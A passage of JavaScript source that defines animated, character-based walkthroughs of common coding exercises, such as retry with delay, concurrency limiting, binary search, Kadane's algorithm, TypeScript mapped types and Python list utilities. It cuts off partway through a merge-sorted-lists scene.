      ['',900,['move','c1',sx[0],44],['move','c3',sx[1],44],['hush','lu']],
      ['get(2) returns -1 because key 2 is gone.',1600,['set','cmd',{t:'get(2) → -1',bad:1}],['say','lu','Gone: -1']],
      ['A Map keeps insertion order, so delete + set moves a key to the newest end.',2400,['hush','lu'],['party']]]};
})());

pfAdd('retry',(()=>{
  const I={tries:pfText(20,36,'try 1 of 4',{size:18}),track:pfFrame(150,60,260,24,'wait 500 ms',{op:0}),bar:pfBox(150,60,'',{w:0,h:24,fill:'acc',op:0}),
    log:pfFrame(440,30,190,120,'log'),l1:pfText(452,64,'✗ try 1 failed',{size:15,col:'bad',op:0}),l2:pfText(452,94,'✗ try 2 failed',{size:15,col:'bad',op:0}),
    l3:pfText(452,124,'✓ try 3 worked',{size:15,col:'ok',op:0}),ok:pfChip(520,190,'"ok"',{op:0,size:17})};
  const fail=(n,l)=>[[`Try ${n}: Rae calls fn().`,1000,['set','tries',{t:`try ${n} of 4`}],['walk','rae',420],['say','rae','fn()?']],
    ['The promise rejects.',1000,['shake','srv'],['say','srv','Error!'],['show',l],['hush','rae']],
    ['Rae waits for the delay before trying again.',1500,['walk','rae',90],['hush','srv'],['show','track'],['show','bar'],['set','bar',{w:0}]],
    ['',900,['set','bar',{w:260}]]];
  return{title:'Watch Rae retry a flaky request',sub:'retry(fn, 3, 500): try, and after a failure wait 500 ms and try again, up to 3 more times.',
    cast:{rae:{name:'Rae retries',col:'teal',x:90},srv:{name:'fn (flaky)',col:'coral',hat:1,x:520}},items:I,
    steps:[['fn sometimes fails. Rae will try up to 4 times in total.',1600],...fail(1,'l1'),...fail(2,'l2'),
      ['Try 3: Rae calls fn() again.',1100,['set','tries',{t:'try 3 of 4'}],['walk','rae',420],['hide','track'],['hide','bar'],['say','rae','fn()?']],
      ['This time it resolves with "ok".',1100,['say','srv','Here you go!'],['show','l3'],['pick','srv','ok'],['hush','rae']],
      ['',900,['give','srv','rae','ok'],['hush','srv']],
      ['retry resolves with "ok". If all 4 tries had failed, it would reject with the last error.',2400,['jump','rae'],['party']]]};
})());

pfAdd('concurrency-limit',(()=>{
  const I={q:pfFrame(20,30,260,64,'tasks (queue)'),res:pfFrame(320,30,310,64,'results (same order)'),lim:pfText(20,130,'limit = 2',{size:18})};
  [0,1,2,3,4].forEach(i=>{I['t'+i]=pfChip(48+i*50,62,'T'+i,{size:16});I['r'+i]=pfBox(330+i*60,42,'',{w:52,h:40,size:16,sub:'['+i+']'});});
  const done=(w,i,cap)=>[[cap,1000,['drop',w,'t'+i,356+i*60,62],['say',w,`T${i} done!`]],['',300,['set','r'+i,{t:'R'+i,ok:1}],['hide','t'+i]]];
  const take=(w,i,cap)=>[[cap,900,['pick',w,'t'+i],['hush',w]]];
  return{title:'Watch two workers share five tasks',sub:'runWithLimit(tasks, 2): at most 2 tasks run at once, and the next starts as soon as one finishes.',
    cast:{w1:{name:'worker 1',col:'teal',x:330},w2:{name:'worker 2',col:'coral',x:460}},items:I,
    steps:[['There are 5 tasks and room for only 2 at a time.',1600],
      ...take('w1',0,'Worker 1 takes T0.'),...take('w2',1,'Worker 2 takes T1.'),
      ['Both run at the same time.',1200,['say','w1','working…'],['say','w2','working…']],
      ...done('w2',1,'T1 is quick and finishes first. Its result goes in slot 1.'),...take('w2',2,'Worker 2 takes the next task, T2, straight away.'),
      ...done('w1',0,'T0 finishes. Slot 0.'),...take('w1',3,'Worker 1 takes T3.'),
      ...done('w2',2,'T2 finishes. Slot 2.'),...take('w2',4,'Worker 2 takes the last one, T4.'),
      ...done('w1',3,'T3 finishes. Slot 3. No tasks left for worker 1.'),...done('w2',4,'T4 finishes. Slot 4.'),
      ['Never more than 2 at once, and the results are in task order.',2400,['hush','w1'],['hush','w2'],['set','res',{ok:1}],['party']]]};
})());

pfAdd('bind',(()=>{
  const I={g:pfFrame(200,22,430,64,'greet(greeting, name)'),gt:pfText(214,60,'greeting + ", " + name + this.mark',{size:15}),
    b:pfFrame(200,118,430,64,'hi = greet.myBind(…)',{op:0}),th:pfChip(120,190,'this = { mark: "!" }',{op:0,size:14}),hi:pfChip(120,190,'"Hi"',{op:0,size:16}),
    as:pfChip(120,190,'"Asha"',{op:0,size:16}),res:pfText(214,230,'"Hi, Asha!"',{size:22,col:'ok',bold:1,op:0})};
  return{title:'Watch Bea build bind herself',sub:'hi = greet.myBind({ mark: "!" }, "Hi"), then hi("Asha").',
    cast:{bea:{name:'Bea binds',col:'teal',x:120}},items:I,
    steps:[['greet uses this.mark, so it needs the right this to work.',1700],
      ['myBind saves the this value…',1000,['pick','bea','th']],
      ['…and the first argument, "Hi".',1000,['pick','bea','hi']],
      ['It returns a new function, hi, with both stored inside.',1300,['show','b'],['drop','bea','th',320,150],['drop','bea','hi',480,150]],
      ['Later, hi("Asha") is called with one more argument.',1100,['pick','bea','as']],
      ['',900,['drop','bea','as',585,150]],
      ['hi calls fn.apply(thisArg, ["Hi", "Asha"]).',1500,['set','b',{hl:1}],['set','g',{hl:1}],['say','bea','apply!']],
      ['Result: "Hi, Asha!". this.mark came from the stored this.',2200,['show','res'],['set','b',{hl:0,ok:1}],['set','g',{hl:0}],['hush','bea'],['jump','bea'],['party']]]};
})());

// ---------- Data structures and algorithms ----------
pfAdd('valid-parentheses',(()=>{
  const s='{[()]}',I={tube:pfFrame(470,60,70,200,'stack',{dash:1}),res:pfText(20,140,'',{size:20,bold:1})},cx=i=>30+i*58+24,sy=[218,170,122];
  [...s].forEach((c,i)=>{I['c'+i]=pfBox(30+i*58,30,c,{w:48,h:46,size:22});if(i<3)I['p'+i]=pfChip(cx(i),52,c,{op:0,size:22});});
  const push=(i,cap)=>[[cap,900,['walk','sid',cx(i)],['set','c'+i,{hl:1}]],['',800,['pick','sid','p'+i]],['',900,['drop','sid','p'+i,505,sy[i]],['set','c'+i,{hl:0}],['say','stacy','push']]];
  const pop=(i,j,cap)=>[[cap,900,['walk','sid',cx(i)],['set','c'+i,{hl:1}],['hush','stacy']],
    ['',1000,['say','stacy','pop: '+s[j]+' matches!'],['set','p'+j,{ok:1}],['set','c'+i,{hl:0,ok:1}],['set','c'+j,{ok:1}]],['',500,['hide','p'+j]]];
  return{title:'Watch Sid and Stacy check brackets',sub:'isValid("{[()]}"). Openers go on a stack; each closer must match the top.',
    cast:{sid:{name:'Sid reads',col:'teal',x:40},stacy:{name:'Stacy (stack)',col:'acc',glasses:1,x:585}},items:I,
    steps:[['Sid reads one bracket at a time. Stacy keeps the open ones on a stack.',1700],
      ...push(0,'{ opens: push it.'),...push(1,'[ opens: push it.'),...push(2,'( opens: push it.'),
      ...pop(3,2,') closes. The top of the stack is (, which matches.'),...pop(4,1,'] closes. The top is [, a match.'),...pop(5,0,'} closes. The top is {, a match.'),
      ['The stack is empty at the end, so the string is valid.',1700,['set','res',{t:'isValid → true',ok:1}],['jump','sid'],['party']],
      ['In "([)]", ] would meet ( on top of the stack, so that string returns false.',2400,['hush','stacy']]]};
})());

pfAdd('longest-substring',(()=>{
  const s='abcabcbb',cx=i=>20+i*54+23,I={win:pfFrame(16,32,54,56,'window'),best:pfText(470,50,'best = 0',{size:20,bold:1}),last:pfText(470,90,'',{size:15,col:'mute'})};
  [...s].forEach((c,i)=>{I['c'+i]=pfBox(20+i*54,40,c,{w:46,h:42,size:20,sub:String(i)});});
  const W=(l,r)=>['set','win',{x:16+l*54,w:(r-l)*54+54}];
  const at=(r,l,best,cap,say,last)=>[[cap,1200,['walk','R',cx(r)+(l===r?26:12)],['walk','L',cx(l)-(l===r?26:12)],W(l,r),['set','best',{t:'best = '+best}],['set','last',{t:last}],['say','R',say],['set','c'+r,{hl:1}]],['',300,['set','c'+r,{hl:0}]]];
  return{title:'Watch Lin and Ray slide a window',sub:'lengthOfLongestSubstring("abcabcbb"). The window between them never holds a repeated letter.',
    cast:{L:{name:'left',col:'coral',x:31},R:{name:'right',col:'teal',x:55}},items:I,
    steps:[['Right moves one letter at a time. Left jumps forward only when a letter repeats.',1800],
      ...at(0,0,1,'a: new letter. Window "a".','new!','a→0'),...at(1,0,2,'b: new. Window "ab".','new!','a→0 b→1'),...at(2,0,3,'c: new. Window "abc", length 3.','new!','a→0 b→1 c→2'),
      ...at(3,1,3,'a again! It was at 0, so left jumps to 1. Window "bca".','repeat!','a→3 b→1 c→2'),
      ...at(4,2,3,'b again: left jumps to 2. Window "cab".','repeat!','a→3 b→4 c→2'),
      ...at(5,3,3,'c again: left jumps to 3. Window "abc".','repeat!','a→3 b→4 c→5'),
      ...at(6,5,3,'b again: it was at 4, so left jumps to 5. Window "cb".','repeat!','b→6 c→5'),
      ...at(7,7,3,'b again: left jumps to 7. Window "b".','repeat!','b→7'),
      ['The best window was 3 letters long, so the answer is 3. Each letter is visited once: O(n).',2400,['hush','R'],['set','best',{ok:1}],['party']]]};
})());

pfAdd('merge-intervals',(()=>{
  const X=v=>30+v*32,inp=[[8,10],[1,3],[15,18],[2,6]],I={axis:pfLine(X(0),250,X(18),250,{col:'line',draw:1,sw:2}),res:pfText(20,30,'',{size:18,bold:1,col:'ok'})};
  [0,3,6,9,12,15,18].forEach(v=>{I['t'+v]=pfText(X(v),268,String(v),{anchor:'middle',size:12,col:'mute'});});
  inp.forEach(([a,b],i)=>{I['i'+i]=pfBox(X(a),48+i*34,`${a}–${b}`,{w:X(b)-X(a),h:26,size:14});});
  I.o1=pfBox(X(1),196,'1–3',{w:X(3)-X(1),h:30,size:14,op:0,ok:1});I.o2=pfBox(X(8),196,'8–10',{w:X(10)-X(8),h:30,size:14,op:0,ok:1});I.o3=pfBox(X(15),196,'15–18',{w:X(18)-X(15),h:30,size:14,op:0,ok:1});
  return{title:'Watch Mia merge overlapping intervals',sub:'merge([[8,10],[1,3],[15,18],[2,6]]). Sort by start, then join each interval with the last one if they overlap.',
    cast:{mia:{name:'Mia merges',col:'teal',x:40}},h:420,gy:400,items:I,
    steps:[['Here are the intervals on a number line, in the order they came.',1700],
      ['First sort them by start: 1, 2, 8, 15.',1500,['move','i1',X(1),48],['move','i3',X(2),82],['move','i0',X(8),116],['move','i2',X(15),150]],
      ['[1, 3] starts the result.',1100,['walk','mia',X(2)],['set','i1',{hl:1}],['show','o1']],
      ['[2, 6] starts at 2, before 3 ends, so they overlap. Stretch the last one to 6.',1600,['walk','mia',X(4)],['set','i1',{hl:0}],['set','i3',{hl:1}],['set','o1',{w:X(6)-X(1),t:'1–6'}],['say','mia','2 ≤ 3: overlap!']],
      ['[8, 10] starts after 6, so it is a new interval.',1400,['walk','mia',X(9)],['set','i3',{hl:0}],['set','i0',{hl:1}],['show','o2'],['say','mia','8 > 6: new one.']],
      ['[15, 18] starts after 10: another new one.',1400,['walk','mia',X(16)],['set','i0',{hl:0}],['set','i2',{hl:1}],['show','o3'],['say','mia','15 > 10: new one.']],
      ['Result: [[1, 6], [8, 10], [15, 18]]. Touching intervals like [1, 4] and [4, 5] merge too.',2400,['set','i2',{hl:0}],['set','res',{t:'[[1, 6], [8, 10], [15, 18]]'}],['hush','mia'],['party']]]};
})());

pfAdd('max-subarray',(()=>{
  const N=[-2,1,-3,4,-1,2,1,-5,4],cx=i=>20+i*58+25,I={run:pfFrame(16,32,58,60,'current run'),here:pfText(20,130,'here = -2',{size:18}),best:pfText(220,130,'best = -2',{size:18,bold:1})};
  N.forEach((v,i)=>{I['c'+i]=pfBox(20+i*58,40,String(v),{w:50,h:42,size:18});});
  const R=(s,e)=>['set','run',{x:16+s*58,w:(e-s)*58+58}];
  const st=(i,s,here,best,cap,say)=>[[cap,1300,['walk','kay',cx(i)],R(s,i),['set','here',{t:'here = '+here}],['set','best',{t:'best = '+best}],['say','kay',say]]];
  return{title:'Watch Kay find the best run of numbers',sub:'maxSubArray([-2, 1, -3, 4, -1, 2, 1, -5, 4]) with Kadane’s algorithm.',
    cast:{kay:{name:'Kay keeps a running sum',col:'teal',x:45}},h:370,gy:350,items:I,
    steps:[['Kay walks once. At each number: keep adding to the run, or start a new run here?',1900,['say','kay','Start at -2.']],
      ...st(1,1,1,1,'1 beats -2 + 1, so start a new run at 1.','Start over: 1'),
      ...st(2,1,-2,1,'1 + -3 = -2 beats -3, so keep the run. Best is still 1.','Keep: -2'),
      ...st(3,3,4,4,'4 beats -2 + 4, so start fresh at 4. Best is now 4.','Start over: 4'),
      ...st(4,3,3,4,'4 + -1 = 3. Keep going.','Keep: 3'),
      ...st(5,3,5,5,'3 + 2 = 5. New best.','Keep: 5'),
      ...st(6,3,6,6,'5 + 1 = 6. New best!','Keep: 6!'),
      ...st(7,3,1,6,'6 + -5 = 1 still beats -5, so keep it. Best stays 6.','Keep: 1'),
      ...st(8,3,5,6,'1 + 4 = 5. Best stays 6.','Keep: 5'),
      ['The best run is [4, -1, 2, 1] with sum 6, found in one pass: O(n).',2400,R(3,6),['set','c3',{ok:1}],['set','c4',{ok:1}],['set','c5',{ok:1}],['set','c6',{ok:1}],['set','best',{ok:1}],['hush','kay'],['party']]]};
})());

pfAdd('binary-search',(()=>{
  const N=[1,3,5,7,9,11,13],cx=i=>30+i*82+32,I={tg:pfText(20,26,'target = 9',{size:18,bold:1}),lo:pfText(cx(0),130,'lo',{anchor:'middle',col:'coral',size:16}),hi:pfText(cx(6),130,'hi',{anchor:'middle',col:'acc',size:16})};
  N.forEach((v,i)=>{I['c'+i]=pfBox(30+i*82,40,String(v),{w:64,h:48,size:20,sub:String(i)});});
  return{title:'Watch Bo halve the search',sub:'binarySearch([1, 3, 5, 7, 9, 11, 13], 9). Bo always checks the middle and throws away half.',
    cast:{bo:{name:'Bo checks the middle',col:'teal',x:cx(3)}},items:I,
    steps:[['The array is sorted, so Bo can rule out half of it with each check.',1700],
      ['lo = 0, hi = 6, so mid = 3. nums[3] is 7.',1300,['walk','bo',cx(3)],['set','c3',{hl:1}],['say','bo','7 < 9']],
      ['7 is smaller than 9, so 9 must be on the right. lo = 4.',1400,['set','c0',{dim:1}],['set','c1',{dim:1}],['set','c2',{dim:1}],['set','c3',{dim:1,hl:0}],['move','lo',cx(4),130],['hush','bo']],
      ['mid = (4 + 6) >> 1 = 5. nums[5] is 11.',1300,['walk','bo',cx(5)],['set','c5',{hl:1}],['say','bo','11 > 9']],
      ['11 is bigger, so 9 is on the left. hi = 4.',1400,['set','c5',{dim:1,hl:0}],['set','c6',{dim:1}],['move','hi',cx(4),150],['hush','bo']],
      ['mid = 4. nums[4] is 9. Found it!',1400,['walk','bo',cx(4)],['set','c4',{ok:1}],['say','bo','9! Index 4.'],['jump','bo'],['party']],
      ['3 checks instead of 5: O(log n). If lo passes hi, the answer is -1.',2300,['hush','bo']]]};
})());

// ---------- TypeScript ----------
pfAdd('ts-pick',(()=>{
  const I={todo:pfFrame(20,30,280,140,'interface Todo'),pk:pfFrame(340,30,290,140,'MyPick<Todo, "title" | "done">'),
    kt:pfBox(34,44,'title: string',{w:250,h:32,size:15}),kd:pfBox(34,84,'done: boolean',{w:250,h:32,size:15}),kg:pfBox(34,124,'tags: string[]',{w:250,h:32,size:15}),
    nope:pfChip(80,250,'"nope"',{op:0,size:16})};
  return{title:'Watch Pip build Pick by hand',sub:'type MyPick<T, K extends keyof T> = { [P in K]: T[P] }.',
    cast:{pip:{name:'Pip picks keys',col:'teal',x:80},ts:{name:'TS checker',col:'acc',glasses:1,x:570}},h:380,gy:360,items:I,
    steps:[['K is "title" | "done". The mapped type [P in K] loops over those keys only.',1900],
      ['P = "title": copy title with its type, T["title"].',1300,['walk','pip',160],['set','kt',{hl:1}],['say','pip','title'],['move','kt',356,50,30]],
      ['P = "done": copy done: boolean.',1300,['set','kt',{hl:0,ok:1}],['set','kd',{hl:1}],['say','pip','done'],['move','kd',356,94,30]],
      ['tags is not in K, so it is left out.',1300,['set','kd',{hl:0,ok:1}],['set','kg',{dim:1}],['say','pip','Not tags.']],
      ['K extends keyof T: only real keys of Todo are allowed in K.',1300,['pick','pip','nope'],['say','pip','What about "nope"?']],
      ['"nope" is not a key of Todo, so the checker reports an error.',2000,['give','pip','ts','nope'],['set','nope',{bad:1}],['shake','ts'],['say','ts','Not a key of Todo!'],['hush','pip']],
      ['Result: { title: string; done: boolean }.',2200,['hide','nope'],['hush','ts'],['set','pk',{ok:1}],['party']]]};
})());

pfAdd('ts-deep-readonly',(()=>{
  const I={na:pfBox(30,30,'a: { … }',{w:180,h:36,size:15}),nb:pfBox(70,80,'b: number[ ]',{w:180,h:36,size:15}),nf:pfBox(320,30,'f: () => void',{w:200,h:36,size:15}),
    l1:pfLine(60,66,90,80,{col:'line',draw:1,sw:2}),wr:pfText(20,160,'',{size:16})};
  return{title:'Watch Rhea lock every level',sub:'DeepReadonly<{ a: { b: number[] }; f: () => void }>. Every property, at every depth, becomes readonly.',
    cast:{rhea:{name:'Rhea adds readonly',col:'teal',x:120}},items:I,
    steps:[['Rhea visits each property. If it is an object, she goes inside and does the same.',1800],
      ['a: add readonly. Its value is an object, so recurse into it.',1400,['walk','rhea',120],['set','na',{t:'readonly a: { … }',ok:1,w:220}],['say','rhea','readonly!']],
      ['b: add readonly, and the array becomes readonly number[] too.',1500,['walk','rhea',160],['set','nb',{t:'readonly b: readonly number[ ]',ok:1,w:290}],['say','rhea','Inside too!']],
      ['f is a function. T[K] extends Function, so it stays as it is.',1500,['walk','rhea',420],['set','nf',{t:'readonly f: () => void',hl:1,w:230}],['say','rhea','Leave functions.']],
      ['Now any write fails at compile time, even deep down.',1700,['set','wr',{t:'c.a.b.push(1) → error: readonly',bad:1}],['shake','rhea'],['say','rhea','Locked!']],
      ['Recursion makes it reach every level.',2000,['hush','rhea'],['party']]]};
})());

pfAdd('ts-group-by',(()=>{
  const I={odd:pfFrame(330,40,140,100,'"odd"'),even:pfFrame(490,40,140,100,'"even"'),ty:pfText(330,170,'Record<"odd" | "even", number[]>',{size:14,op:0})};
  [1,2,3].forEach((n,i)=>{I['n'+i]=pfChip(60+i*70,50,String(n));});
  const put=(i,cap,say,x,y)=>[[cap,1000,['walk','gus',60+i*70],['pick','gus','n'+i],['say','gus',say]],['',900,['drop','gus','n'+i,x,y],['hush','gus']]];
  return{title:'Watch Gus sort items into groups',sub:'groupBy([1, 2, 3], n => (n % 2 ? "odd" : "even")).',
    cast:{gus:{name:'Gus groups',col:'teal',x:60}},items:I,
    steps:[['For each item, the key function gives a group name. The item goes in that group.',1800],
      ...put(0,'1 % 2 is 1, so "odd".','odd',370,90),...put(1,'2 % 2 is 0, so "even".','even',530,90),...put(2,'3 is odd.','odd',430,90),
      ['K is inferred as "odd" | "even", so the type is Record<"odd" | "even", number[]>.',2200,['show','ty'],['set','odd',{ok:1}],['set','even',{ok:1}],['party']]]};
})());

pfAdd('ts-pluck',(()=>{
  const I={u1:pfBox(20,30,'{ name: "Asha", age: 30 }',{w:270,h:40,size:15}),u2:pfBox(20,80,'{ name: "Ravi", age: 25 }',{w:270,h:40,size:15}),
    out:pfFrame(330,30,300,90,'pluck(users, "name"): string[]'),a:pfChip(110,50,'"Asha"',{op:0,size:16}),r:pfChip(110,100,'"Ravi"',{op:0,size:16}),nope:pfChip(80,190,'"nope"',{op:0,size:16})};
  return{title:'Watch Pia pluck one key from each item',sub:'pluck(users, "name"). K extends keyof T, and the result type is T[K][].',
    cast:{pia:{name:'Pia plucks',col:'teal',x:80},ts:{name:'TS checker',col:'acc',glasses:1,x:570}},items:I,
    steps:[['key is "name", so T[K] is string and the result is string[].',1800],
      ['Item 1: take its name.',1000,['walk','pia',110],['set','u1',{hl:1}],['pick','pia','a']],
      ['',900,['drop','pia','a',400,75],['set','u1',{hl:0}]],
      ['Item 2: take its name.',1000,['set','u2',{hl:1}],['pick','pia','r']],
      ['',900,['drop','pia','r',500,75],['set','u2',{hl:0}],['set','out',{ok:1}]],
      ['With "age", T[K] is number, so the result would be number[].',1600,['say','pia','age → number[]']],
      ['"nope" is not a key, so the call does not compile.',2000,['hush','pia'],['pick','pia','nope']],
      ['',1700,['give','pia','ts','nope'],['set','nope',{bad:1}],['shake','ts'],['say','ts','Not a key!']],
      ['Types follow the key you pass in.',1600,['hide','nope'],['hush','ts'],['party']]]};
})());

pfAdd('ts-awaited',(()=>{
  const I={o:pfFrame(30,40,300,130,'Promise<…>'),i:pfFrame(60,66,240,90,'Promise<…>'),c:pfBox(130,90,'number',{w:100,h:40,size:17}),
    res:pfText(350,80,'',{size:15,bold:1}),b:pfChip(450,150,'boolean',{op:0,size:16})};
  return{title:'Watch Una unwrap a promise type',sub:'type MyAwaited<T> = T extends Promise<infer U> ? MyAwaited<U> : T.',
    cast:{una:{name:'Una unwraps',col:'teal',x:180}},items:I,
    steps:[['T is Promise<Promise<number>>, a gift box inside a gift box.',1800],
      ['Is T a Promise? Yes. infer U takes what is inside: Promise<number>.',1500,['say','una','Open it!'],['set','o',{hl:1}]],
      ['',800,['hide','o']],
      ['MyAwaited<U> asks again. U is a Promise too, so open it: number.',1500,['set','i',{hl:1}],['say','una','Again!']],
      ['',800,['hide','i']],
      ['number is not a Promise, so the recursion stops there.',1500,['set','c',{ok:1}],['say','una','Done: number'],['set','res',{t:'MyAwaited<…> = number',ok:1}],['jump','una']],
      ['A type that is not a promise, like boolean, stays the same.',2000,['show','b'],['set','res',{t:'MyAwaited<boolean> = boolean'}],['hush','una'],['party']]]};
})());

// ---------- Python ----------
pfAdd('py-reverse-words',(()=>{
  const W=['the','sky','is','blue'],I={src:pfText(20,36,'s = "the sky is blue"',{size:18}),sp:pfText(20,76,'s.split()',{size:14,col:'mute',op:0}),
    rv:pfText(360,76,'reversed',{size:14,col:'mute',op:0}),j:pfText(360,170,'',{size:18,col:'ok',bold:1})};
  W.forEach((w,i)=>{I['w'+i]=pfChip(50+i*72,110,w,{op:0,size:16});});
  const mv=(i,k)=>['',800,['move','w'+i,390+k*66,110,40]];
  return{title:'Watch Rex reverse the words',sub:'reverse_words("the sky is blue") returns "blue is sky the".',
    cast:{rex:{name:'Rex',col:'teal',x:300}},items:I,
    steps:[['split() with no argument cuts on any run of spaces and drops the empty bits.',1800,['show','sp'],['show','w0'],['show','w1'],['show','w2'],['show','w3']],
      ['reversed() walks the words from the end.',1400,['show','rv'],['say','rex','Last word first!']],
      mv(3,0),mv(2,1),mv(1,2),mv(0,3),
      ['" ".join puts exactly one space between them.',1800,['set','j',{t:'"blue is sky the"'}],['hush','rex'],['jump','rex'],['party']],
      ['Extra spaces at the start, end or middle disappear, because split() already dropped them.',2300]]};
})());

pfAdd('py-palindrome',(()=>{
  const s='Taco cat!',cx=i=>20+i*66+28,I={res:pfText(20,150,'',{size:20,bold:1})};
  [...s].forEach((c,i)=>{I['c'+i]=pfBox(20+i*66,40,c===' '?'␣':c,{w:56,h:46,size:20});});
  const cmp=(l,r,cap)=>[[cap,1300,['walk','L',cx(l)],['walk','R',cx(r)],['set','c'+l,{hl:1}],['set','c'+r,{hl:1}],['say','R',`${s[l].toLowerCase()} = ${s[r].toLowerCase()}`]],
    ['',600,['set','c'+l,{hl:0,ok:1}],['set','c'+r,{hl:0,ok:1}],['hush','R']]];
  return{title:'Watch two pointers check a palindrome',sub:'is_palindrome("Taco cat!"). Skip anything that is not a letter or digit, and ignore case.',
    cast:{L:{name:'left',col:'coral',x:cx(0)},R:{name:'right',col:'teal',x:cx(8)}},items:I,
    steps:[['Left starts at the front, right at the back. They walk towards each other.',1800],
      ['"!" is not a letter, so right skips it.',1300,['set','c8',{dim:1}],['walk','R',cx(7)],['say','R','skip !']],
      ...cmp(0,7,'T and t are the same letter once lowered.'),...cmp(1,6,'a and a match.'),...cmp(2,5,'c and c match.'),
      ['The space is skipped too.',1200,['set','c4',{dim:1}],['walk','L',cx(3)-26],['walk','R',cx(3)+26],['say','L','skip space']],
      ['The pointers met without a mismatch, so it is a palindrome.',1700,['set','c3',{ok:1}],['set','res',{t:'is_palindrome → True',ok:1}],['hush','L'],['jump','L'],['jump','R'],['party']],
      ['It uses O(1) extra space: no cleaned copy of the string.',2200]]};
})());

pfAdd('py-group-anagrams',(()=>{
  const W=['eat','tea','tan','ate','nat','bat'],K=['aet','aet','ant','aet','ant','abt'],B={aet:20,ant:225,abt:430},cnt={aet:0,ant:0,abt:0},I={};
  Object.keys(B).forEach(k=>{I['b'+k]=pfFrame(B[k],90,190,100,'key "'+k+'"');});W.forEach((w,i)=>{I['w'+i]=pfChip(50+i*92,40,w,{size:16});});
  const steps=[['Sort each word’s letters. Anagrams give the same sorted key.',1800]];
  W.forEach((w,i)=>{const k=K[i],n=cnt[k]++;steps.push([`"${w}" sorted is "${k}".`,1000,['walk','ana',50+i*92],['pick','ana','w'+i],['say','ana',`${w} → ${k}`]],
    ['',800,['drop','ana','w'+i,B[k]+40+n*58,140],['hush','ana']]);});
  steps.push(['groups.values(): [["eat","tea","ate"], ["tan","nat"], ["bat"]].',2400,['set','baet',{ok:1}],['set','bant',{ok:1}],['set','babt',{ok:1}],['party']]);
  return{title:'Watch Ana group anagrams',sub:'group_anagrams(["eat", "tea", "tan", "ate", "nat", "bat"]) with a dict of lists.',
    cast:{ana:{name:'Ana sorts letters',col:'teal',x:50,by:250,bx:150}},items:I,steps};
})());

pfAdd('py-top-k',(()=>{
  const N=[1,1,1,2,2,3],I={res:pfFrame(470,30,160,90,'most_common(2)'),r1:pfChip(510,75,'1',{op:0}),r2:pfChip(580,75,'2',{op:0})},tx={1:40,2:180,3:320},c={1:0,2:0,3:0};
  N.forEach((v,i)=>{I['n'+i]=pfChip(40+i*60,40,String(v));});[1,2,3].forEach(v=>{I['t'+v]=pfBox(tx[v],100,`${v}: 0`,{w:120,h:44,size:17});});
  const steps=[['Counter goes through the list and counts each value.',1700]];
  N.forEach((v,i)=>{c[v]++;steps.push([`${v} → count ${c[v]}.`,800,['walk','cy',40+i*60],['move','n'+i,tx[v]+60,122,40],['set','t'+v,{t:`${v}: ${c[v]}`}]],['',200,['hide','n'+i]]);});
  steps.push(['most_common sorts by count: 1 (3 times), 2 (twice), 3 (once).',1700,['set','t1',{ok:1}],['set','t2',{ok:1}],['set','t3',{dim:1}],['say','cy','1, then 2']],
    ['Take the first 2 values: [1, 2].',2200,['show','r1'],['show','r2'],['hush','cy'],['party']]);
  return{title:'Watch Cy count and pick the top values',sub:'top_k_frequent([1, 1, 1, 2, 2, 3], 2) with collections.Counter.',
    cast:{cy:{name:'Cy counts',col:'teal',x:40}},items:I,steps};
})());

pfAdd('py-flatten',(()=>{
  const I={f1:pfFrame(16,24,370,120,''),f2:pfFrame(80,34,240,100,''),f3:pfFrame(144,44,166,80,''),f4:pfFrame(210,54,90,60,''),
    out:pfFrame(410,30,220,70,'list(walk(items))'),n1:pfBox(26,62,'1',{w:44,h:40}),n2:pfBox(90,62,'2',{w:44,h:40}),n3:pfBox(154,62,'3',{w:44,h:40}),
    n4:pfBox(232,64,'4',{w:44,h:40}),n5:pfBox(332,62,'5',{w:44,h:40})};
  const y=(id,k,cx,cap)=>[[cap,900,['walk','gen',cx]],['',800,['hop','gen'],['say','gen','yield '+id.slice(1)],['move',id,418+k*42,45,40]]];
  return{title:'Watch a generator flatten nested lists',sub:'flatten([1, [2, [3, [4]], 5]]). walk yields numbers and uses yield from for inner lists.',
    cast:{gen:{name:'walk() generator',col:'teal',x:48}},items:I,
    steps:[['walk loops over the list. A number is yielded; a list is handed to walk again.',1800],
      ...y('n1',0,48,'1: yield it.'),
      ['A list: yield from walk(it).',1100,['hide','f2'],['hush','gen']],...y('n2',1,112,'2: yield it.'),
      ['Another list: yield from again.',1000,['hide','f3'],['hush','gen']],...y('n3',2,176,'3: yield it.'),
      ['One more list.',900,['hide','f4'],['hush','gen']],...y('n4',3,254,'4: yield it.'),
      ['Back in the outer list, 5 comes next.',900,['hush','gen']],...y('n5',4,354,'5: yield it.'),
      ['list() collects everything: [1, 2, 3, 4, 5].',2300,['hide','f1'],['set','out',{ok:1}],['hush','gen'],['party']]]};
})());

pfAdd('py-merge-sorted',(()=>{
  const A=[1,3,5],B=[2,4,6],ax=k=>66+k*62,I={la:pfText(20,58,'a',{col:'mute',size:16}),lb:pfText(20,138,'b',{col:'mute',size:16}),out:pfFrame(260,30,370,70,'out'),
    pi:pfText(ax(0),98,'i ↑',{anchor:'middle',col:'coral',size:15,bold:1}),pj:pfText(ax(0),178,'j ↑',{anchor:'middle',col:'teal',size:15,bold:1})};
  A.forEach((v,i)=>{I['a'+i]=pfBox(40+i*62,32,String(v),{w:52,h:42});});B.forEach((v,i)=>{I['b'+i]=pfBox(40+i*62,112,String(v),{w:52,h:42});});
  const ox=k=>272+k*58;
  const take=(id,k,cap,say,i,j)=>[[cap,1100,['say','mira',say],['set',id,{hl:1}]],
    ['',800,['move',id,ox(k),44,40],['set',id,{hl:0,ok:1}],['move','pi',ax(i),98],['move','pj',ax(j),178]]];
  return{title:'Watch Mira merge two sorted lists',sub:'merge_sorted([1, 3, 5], [2, 4, 6]). Each step takes the smaller of the two front items.',
    cast:{mira:{name:'Mira merges',col:'acc',glasses:1,x:450}},items:I,
    steps:[['i points at the front of a, j at the front of b. Mira compares the two items they point at.',1800],
      ...take('a0',0,'1 ≤ 2: take 1 from a. i moves on.','1 ≤ 2',1,0),
      ...take('b0',1,'3 > 2: take 2 from b. j moves on.','3 > 2',1,1),
      ...take('a1',2,'3 ≤ 4: take 3.','3 ≤ 4',2,1),
      ...take('b1',3,'5 > 4: take 4.','5 > 4',2,2),
      ...take('a2',4,'5 ≤ 6: take 5. a is now used up.','5 ≤ 6',3,2),
      ['a is empty, so extend out with what is left of b: 6.',1300,['hide','pi'],['say','mira','Add the rest.'],['move','b2',ox(5),44,40],['set','b2',{ok:1}],['hide','pj']],
